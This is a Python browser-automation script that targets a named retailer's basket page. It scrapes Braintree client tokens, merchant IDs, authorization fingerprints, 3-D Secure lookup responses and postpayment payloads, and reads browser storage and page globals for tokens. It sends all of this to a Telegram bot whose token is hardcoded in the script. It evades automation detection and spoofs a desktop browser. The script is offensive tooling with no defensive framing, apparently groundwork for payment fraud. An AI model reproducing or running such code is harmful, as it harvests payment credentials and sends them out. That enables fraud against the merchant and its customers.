#!/usr/bin/env python3
# ============================================================
#  extract_micks.py — dump all micksgarage braintree data
# ============================================================

import asyncio
import json
import time
import httpx
from playwright.async_api import async_playwright

BASKET_URL = "https://www.micksgarage.com/basket/jfkwlhc79wazxwyuhxrp3"
TG_BOT_TOKEN = "7327856614:AAG9fY6rjp_wPKTLNnQCgoZdzagla3h9-80"
TG_CHAT_ID = "6843321125"

DUMP = {
    "urls": [],
    "braintree_responses": [],
    "braintree_requests": [],
    "client_tokens": [],
    "merchant_id": None,
    "auth_fingerprint": None,
    "basket_data": None,
    "lookup_response": None,
    "postpayment_payload": None,
    "postpayment_response": None,
    "html_snippets": [],
}

CONTEXT_SCRIPTS = """
window.__ext = {
    client_tokens: [],
    merchant_id: null,
    auth_fingerprint: null,
};

// scan initial HTML
(function() {
    const html = document.documentElement.outerHTML;
    const patterns = [
        /wc_braintree_client_token\s*=\s*\["?([^"\]]+)"?\]/gi,
        /client_token["']?\s*[:=]\s*["']([^"']+)["']/gi,
        /braintree[^"']*token["']?\s*[:=]\s*["']([^"']+)["']/gi,
    ];
    for (const p of patterns) {
        let m;
        while ((m = p.exec(html)) !== null) {
            window.__ext.client_tokens.push(m[1].substring(0, 1500));
        }
    }
    // decode base64 client tokens
    for (const t of window.__ext.client_tokens) {
        try {
            const d = atob(t);
            const mid = d.match(/"merchantId":"([^"]+)"/);
            const af = d.match(/"authorizationFingerprint":"([^"]+)"/);
            if (mid) window.__ext.merchant_id = mid[1];
            if (af) window.__ext.auth_fingerprint = af[1];
        } catch(e) {}
    }
})();
"""


def log(msg):
    print(f"[EXTRACT] {msg}", flush=True)


async def tg(text):
    try:
        async with httpx.AsyncClient(timeout=30) as c:
            await c.post(
                f"https://api.telegram.org/bot{TG_BOT_TOKEN}/sendMessage",
                data={"chat_id": TG_CHAT_ID, "text": text[:4000]},
            )
    except Exception:
        pass


async def main():
    await tg("🔍 extract_micks started")
    log("start")

    async with async_playwright() as pw:
        browser = await pw.chromium.launch(
            headless=True,
            args=[
                "--no-sandbox", "--disable-setuid-sandbox",
                "--disable-dev-shm-usage", "--disable-gpu",
                "--disable-blink-features=AutomationControlled",
            ],
        )
        ctx = await browser.new_context(
            user_agent=(
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/139.0.0.0 Safari/537.36"
            ),
            viewport={"width": 1280, "height": 900},
            locale="en-GB",
            timezone_id="Europe/London",
        )
        page = await ctx.new_page()
        await page.add_init_script(CONTEXT_SCRIPTS)

        async def on_request(req):
            url = req.url
            if any(k in url for k in ["braintree", "gatewayservice", "postpayment", "three_d_secure"]):
                DUMP["urls"].append(url[:300])
                try:
                    body = req.post_data
                    if body:
                        DUMP["braintree_requests"].append({
                            "url": url[:300], "method": req.method,
                            "body": body[:4000],
                        })
                        if "guestbraintreepostpayment" in url:
                            DUMP["postpayment_payload"] = body[:8000]
                except Exception:
                    pass

        async def on_response(resp):
            url = resp.url
            if any(k in url for k in ["braintree", "gatewayservice", "postpayment", "three_d_secure"]):
                try:
                    txt = await resp.text()
                    entry = {"url": url[:300], "status": resp.status, "body": txt[:4000]}
                    DUMP["braintree_responses"].append(entry)
                    if "three_d_secure/lookup" in url:
                        DUMP["lookup_response"] = txt[:4000]
                    if "guestbraintreepostpayment" in url:
                        DUMP["postpayment_response"] = txt[:4000]
                except Exception:
                    pass

        page.on("request", on_request)
        page.on("response", on_response)

        # open basket
        log("loading basket")
        try:
            await page.goto(BASKET_URL, wait_until="domcontentloaded", timeout=60000)
            await page.wait_for_timeout(4000)
        except Exception as e:
            log(f"goto err: {e}")

        # run extraction
        try:
            ext = await page.evaluate("() => window.__ext || null")
            if ext:
                if ext.get("client_tokens"):
                    DUMP["client_tokens"] = ext["client_tokens"]
                if ext.get("merchant_id"):
                    DUMP["merchant_id"] = ext["merchant_id"]
                if ext.get("auth_fingerprint"):
                    DUMP["auth_fingerprint"] = ext["auth_fingerprint"]
        except Exception as e:
            log(f"ext err: {e}")

        # scan HTML directly for client token + config
        try:
            html = await page.evaluate("() => document.documentElement.outerHTML")
            if "client_token" in html.lower() or "braintree" in html.lower():
                # store snippets around matches
                import re
                for m in re.finditer(r"braintree[^<>]{0,500}", html, re.I):
                    DUMP["html_snippets"].append(m.group(0)[:600])
                    if len(DUMP["html_snippets"]) >= 10:
                        break
        except Exception as e:
            log(f"html scan err: {e}")

        # page state
        state = await page.evaluate("""() => {
            const d = {};
            // read localStorage/sessionStorage for tokens
            try {
                for (let i = 0; i < localStorage.length; i++) {
                    const k = localStorage.key(i);
                    if (k.toLowerCase().includes('braintree') || k.toLowerCase().includes('token')) {
                        d['ls_' + k] = localStorage.getItem(k).substring(0, 1000);
                    }
                }
            } catch(e) {}
            try {
                for (let i = 0; i < sessionStorage.length; i++) {
                    const k = sessionStorage.key(i);
                    if (k.toLowerCase().includes('braintree') || k.toLowerCase().includes('token')) {
                        d['ss_' + k] = sessionStorage.getItem(k).substring(0, 1000);
                    }
                }
            } catch(e) {}
            // check global vars
            const globals = ['wc_braintree_client_token', 'braintree', 'wc_braintree_params',
                             'braintreeSettings', 'BRAINTREE_DATA', 'wcBraintreeData'];
            for (const g of globals) {
                try {
                    if (window[g]) d['win_' + g] = JSON.stringify(window[g]).substring(0, 2000);
                } catch(e) {}
            }
            return d;
        }""")
        DUMP["page_state"] = state

        await browser.close()

    # Send everything via Telegram
    summary_parts = []

    summary_parts.append(
        f"🔍 extract_micks summary\n"
        f"urls: {len(DUMP['urls'])}\n"
        f"braintree_responses: {len(DUMP['braintree_responses'])}\n"
        f"braintree_requests: {len(DUMP['braintree_requests'])}\n"
        f"client_tokens: {len(DUMP['client_tokens'])}\n"
        f"merchant_id: {DUMP['merchant_id']}\n"
        f"auth_fingerprint: {str(DUMP['auth_fingerprint'])[:60]}"
    )
    await tg(summary_parts[0])

    # client tokens (decoded)
    if DUMP["client_tokens"]:
        for i, t in enumerate(DUMP["client_tokens"][:3]):
            try:
                import base64
                dec = base64.b64decode(t).decode("utf-8", errors="ignore")
                await tg(f"🔑 CLIENT TOKEN #{i} (decoded):\n{dec[:3000]}")
            except Exception:
                await tg(f"🔑 CLIENT TOKEN #{i} (raw):\n{t[:3000]}")

    # merchant + auth
    if DUMP["merchant_id"] or DUMP["auth_fingerprint"]:
        await tg(
            f"⚙️ MERCHANT: {DUMP['merchant_id']}\n"
            f"AUTH: {DUMP['auth_fingerprint']}"
        )

    # postpayment payload
    if DUMP["postpayment_payload"]:
        await tg(f"📦 POSTPAYMENT PAYLOAD:\n{DUMP['postpayment_payload'][:4000]}")

    # postpayment response
    if DUMP["postpayment_response"]:
        await tg(f"✅ POSTPAYMENT RESPONSE:\n{DUMP['postpayment_response'][:4000]}")

    # lookup response
    if DUMP["lookup_response"]:
        await tg(f"🔐 3DS LOOKUP RESPONSE:\n{DUMP['lookup_response'][:4000]}")

    # page state (tokens in storage/globals)
    if DUMP["page_state"]:
        ps_str = json.dumps(DUMP["page_state"], indent=2)
        await tg(f"🗂 PAGE STATE:\n{ps_str[:4000]}")

    # braintree requests (URLs + bodies)
    for i, r in enumerate(DUMP["braintree_requests"][:8]):
        await tg(
            f"📤 REQUEST #{i}\n"
            f"{r['method']} {r['url']}\n"
            f"BODY: {r['body'][:3000]}"
        )

    # braintree responses
    for i, r in enumerate(DUMP["braintree_responses"][:8]):
        await tg(
            f"📥 RESPONSE #{i}\n"
            f"{r['status']} {r['url']}\n"
            f"BODY: {r['body'][:3000]}"
        )

    # save to file
    with open("micks_extract.json", "w") as f:
        json.dump(DUMP, f, indent=2)

    await tg(f"💾 saved micks_extract.json ({len(json.dumps(DUMP))} bytes)")
    log("done")


if __name__ == "__main__":
    asyncio.run(main())
